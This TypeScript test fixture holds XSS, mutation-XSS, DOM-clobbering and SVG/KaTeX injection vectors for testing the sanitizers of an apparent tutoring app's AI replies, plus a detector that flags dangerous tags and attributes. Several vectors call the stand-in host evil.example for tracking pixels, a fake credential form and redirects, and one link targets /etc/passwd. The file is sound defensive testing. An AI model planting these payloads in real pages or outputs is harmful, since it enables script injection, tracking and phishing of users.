// Hostile texts for the sanitizers of tutor replies, and the check of what came out. Written by the
// reviewer of the security boundary, not by the author of the sanitizers: a vector is removed
// only together with the feature it attacks.

/** Markdown as a model could send it (HTML inside Markdown, links, code, formulas). */
export const MARKDOWN_VECTORS: string[] = [
  '<script>window.pwned=1</script>',
  '<img src=x onerror="window.pwned=1">',
  '<img src="https://evil.example/pixel.png">',
  '![track](https://evil.example/pixel.png)',
  '![local](/favicon.svg)',
  '<svg onload="window.pwned=1"><circle r="5"/></svg>',
  '<svg><script>window.pwned=1</script></svg>',
  '<svg><style><img src=x onerror=window.pwned=1></style></svg>',
  '<svg><a xlink:href="javascript:window.pwned=1"><text>x</text></a></svg>',
  '<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 onerror=window.pwned=1&gt;">',
  '<form><math><mtext></form><form><mglyph><style></math><img src onerror=window.pwned=1>',
  '<noscript><p title="</noscript><img src=x onerror=window.pwned=1>">',
  '<template><script>window.pwned=1</script></template>',
  '<iframe src="https://evil.example"></iframe>',
  '<iframe srcdoc="<script>window.pwned=1</script>"></iframe>',
  '<object data="https://evil.example/x.swf"></object><embed src="https://evil.example/x.swf">',
  '<form action="https://evil.example"><input name="key"><button>Sign in</button></form>',
  '<button formaction="javascript:window.pwned=1">x</button>',
  '<base href="https://evil.example/">',
  '<meta http-equiv="refresh" content="0;url=https://evil.example">',
  '<link rel="stylesheet" href="https://evil.example/x.css">',
  '<style>@import url(https://evil.example/x.css); body{display:none}</style>',
  '<div style="position:fixed;inset:0;background:url(https://evil.example/x)">cover</div>',
  '<p id="app" class="shell" name="location">clobber</p>',
  '<a id="router" name="router" href="#x">clobber</a>',
  '<div data-testid="composer-send" data-flip>spoofed hook</div>',
  '<video src="https://evil.example/x.mp4" autoplay></video><audio src="https://evil.example/x.mp3" autoplay></audio>',
  '<details open ontoggle="window.pwned=1">x</details>',
  '<a href="javascript:window.pwned=1">x</a>',
  '[x](javascript:window.pwned=1)',
  '[x](JaVaScRiPt:window.pwned=1)',
  '[x](java&#x0A;script:window.pwned=1)',
  '[x](&#106;avascript:window.pwned=1)',
  '[x](data:text/html;base64,PHNjcmlwdD53aW5kb3cucHduZWQ9MTwvc2NyaXB0Pg==)',
  '[x](vbscript:msgbox)',
  '[x](file:///etc/passwd)',
  '[x](tauri://localhost/)',
  '[x](ipc://localhost/tutor_key_set)',
  '[x](//evil.example/path)',
  '[x][r]\n\n[r]: javascript:window.pwned=1 "t"',
  '<javascript:window.pwned=1>',
  '[x](https://ok.example "\\" onmouseover=\\"window.pwned=1")',
  '```"><img src=x onerror=window.pwned=1>\ncode\n```',
  '```html\n</code></pre><img src=x onerror=window.pwned=1>\n```',
  '`</code><img src=x onerror=window.pwned=1>`',
  '| a |\n|---|\n| <img src=x onerror=window.pwned=1> |',
  '# <img src=x onerror=window.pwned=1>',
  '$\\href{javascript:window.pwned=1}{x}$',
  '$$\\url{javascript:window.pwned=1}$$',
  '$\\includegraphics{https://evil.example/x.png}$',
  '$\\htmlData{testid=composer-send}{x}$',
  '$\\htmlStyle{position:fixed;inset:0}{x}$',
  '$\\htmlId{app}{x}\\htmlClass{shell}{x}$',
  '$<img src=x onerror=window.pwned=1>$',
  '$$</span><img src=x onerror=window.pwned=1>$$',
  '$\\text{</annotation><img src=x onerror=window.pwned=1>}$',
  '$\\def\\a{\\a\\a}\\a$',
  '$\\rule{99999em}{99999em}$',
  // Text that looks like whatever placeholder stands for a formula while Markdown is cleaned.
  '<span data-math="0">x</span><span class="math" data-tex="\\href{javascript:window.pwned=1}{x}">x</span>',
  '<span data-tex="\\url{javascript:window.pwned=1}"></span> \u0000math0\u0000 @@MATH0@@ $x$',
]

/** SVG that must come out harmless or not at all (`null`). */
export const SVG_VECTORS: string[] = [
  '<svg viewBox="0 0 10 10"><script>window.pwned=1</script><rect width="5" height="5"/></svg>',
  '<svg viewBox="0 0 10 10" onload="window.pwned=1"><rect width="5" height="5"/></svg>',
  '<svg viewBox="0 0 10 10"><rect width="5" height="5" onclick="window.pwned=1" onfocus="window.pwned=1" tabindex="0"/></svg>',
  '<svg viewBox="0 0 10 10"><foreignObject><body xmlns="http://www.w3.org/1999/xhtml"><img src="x" onerror="window.pwned=1"/></body></foreignObject><rect width="5" height="5"/></svg>',
  '<svg viewBox="0 0 10 10"><image href="https://evil.example/x.png" width="5" height="5"/><rect width="5" height="5"/></svg>',
  '<svg viewBox="0 0 10 10"><use href="https://evil.example/x.svg#a"/><use xlink:href="#a"/><rect width="5" height="5"/></svg>',
  '<svg viewBox="0 0 10 10"><a href="javascript:window.pwned=1"><rect width="5" height="5"/></a></svg>',
  '<svg viewBox="0 0 10 10"><style>rect{fill:url(https://evil.example/x)} body{display:none}</style><rect width="5" height="5"/></svg>',
  '<svg viewBox="0 0 10 10"><rect width="5" height="5" style="position:fixed;inset:0"/></svg>',
  '<svg viewBox="0 0 10 10"><rect width="5" height="5" fill="url(https://evil.example/x#a)"/></svg>',
  '<svg viewBox="0 0 10 10"><rect width="5" height="5" fill="url(&quot;//evil.example/x&quot;)" filter="url(#f)" mask="url(//evil.example/m)"/></svg>',
  '<svg viewBox="0 0 10 10"><line x2="5" marker-end="url(https://evil.example/m#a)"/></svg>',
  '<svg viewBox="0 0 10 10"><animate attributeName="href" values="javascript:window.pwned=1"/><set attributeName="onclick" to="window.pwned=1"/><rect width="5" height="5"/></svg>',
  '<svg viewBox="0 0 10 10"><title><img src=x onerror=window.pwned=1></title><desc><style><img src=x onerror=window.pwned=1></style></desc><rect width="5" height="5"/></svg>',
  '<svg viewBox="0 0 10 10"><text id="app" class="shell" data-testid="composer-send">x</text></svg>',
  '<svg viewBox="0 0 10 10"><filter id="f"><feImage href="https://evil.example/x.png"/></filter><rect width="5" height="5" filter="url(#f)"/></svg>',
  '<svg viewBox="0 0 10 10"><rect width="5" height="5"/></svg><img src=x onerror=window.pwned=1>',
  '<img src=x onerror=window.pwned=1><svg viewBox="0 0 10 10"><rect width="5" height="5"/></svg>',
  '<div><svg viewBox="0 0 10 10"><rect width="5" height="5"/></svg></div>',
  '<!DOCTYPE svg [<!ENTITY x "<script>window.pwned=1</script>">]><svg viewBox="0 0 10 10"><text>&x;</text></svg>',
  '<math><mtext></mtext></math>',
  'plain text',
  '',
]

const BAD_TAGS = new Set(
  'script style link meta base iframe frame object embed applet img image picture video audio source track form input button select textarea noscript template foreignobject animate animatemotion animatetransform set use a:svg feimage filter title desc portal dialog'.split(' '),
)

/**
 * What is dangerous in a rendered tree, one line each. `own` marks elements the renderer itself adds
 * (the Copy button of a code block): they are not reported for being buttons.
 */
export function dangers(root: ParentNode, own: (el: Element) => boolean = () => false): string[] {
  const out: string[] = []
  for (const el of root.querySelectorAll('*')) {
    const tag = el.localName.toLowerCase()
    const math = !!el.closest('.katex')
    if (BAD_TAGS.has(tag) && !own(el)) out.push(`<${tag}>`)
    if (tag === 'a' && el.namespaceURI !== 'http://www.w3.org/1999/xhtml') out.push('<a> in svg')
    for (const a of el.attributes) {
      const name = a.name.toLowerCase()
      const value = a.value
      if (name.startsWith('on')) out.push(`${tag} ${name}`)
      // KaTeX positions its boxes through the CSSOM, which shows up as a style attribute.
      if (name === 'style' && !math) out.push(`${tag} style`)
      if (name === 'style' && /url\(|position:\s*fixed|expression/i.test(value)) out.push(`${tag} style ${value}`)
      if ((name === 'id' || name === 'name' || name === 'tabindex') && !own(el) && tag !== 'marker') out.push(`${tag} ${name}=${value}`)
      if (name.startsWith('data-') && !own(el)) out.push(`${tag} ${name}`)
      if (name === 'class' && !math && !own(el) && /\b(shell|composer)\b/.test(value)) out.push(`${tag} class=${value}`)
      if (/^(xlink:)?href$/.test(name) && !/^(https?:\/\/[^/]|mailto:)/i.test(value)) out.push(`${tag} href=${value}`)
      if (/^(src|srcset|srcdoc|action|formaction|data|poster|background|ping)$/.test(name)) out.push(`${tag} ${name}`)
      if (/url\(\s*(?!['"]?#)/i.test(value)) out.push(`${tag} ${name}=${value}`)
      if (/^\s*(javascript|vbscript|data):/i.test(value)) out.push(`${tag} ${name}=${value}`)
    }
  }
  return out
}
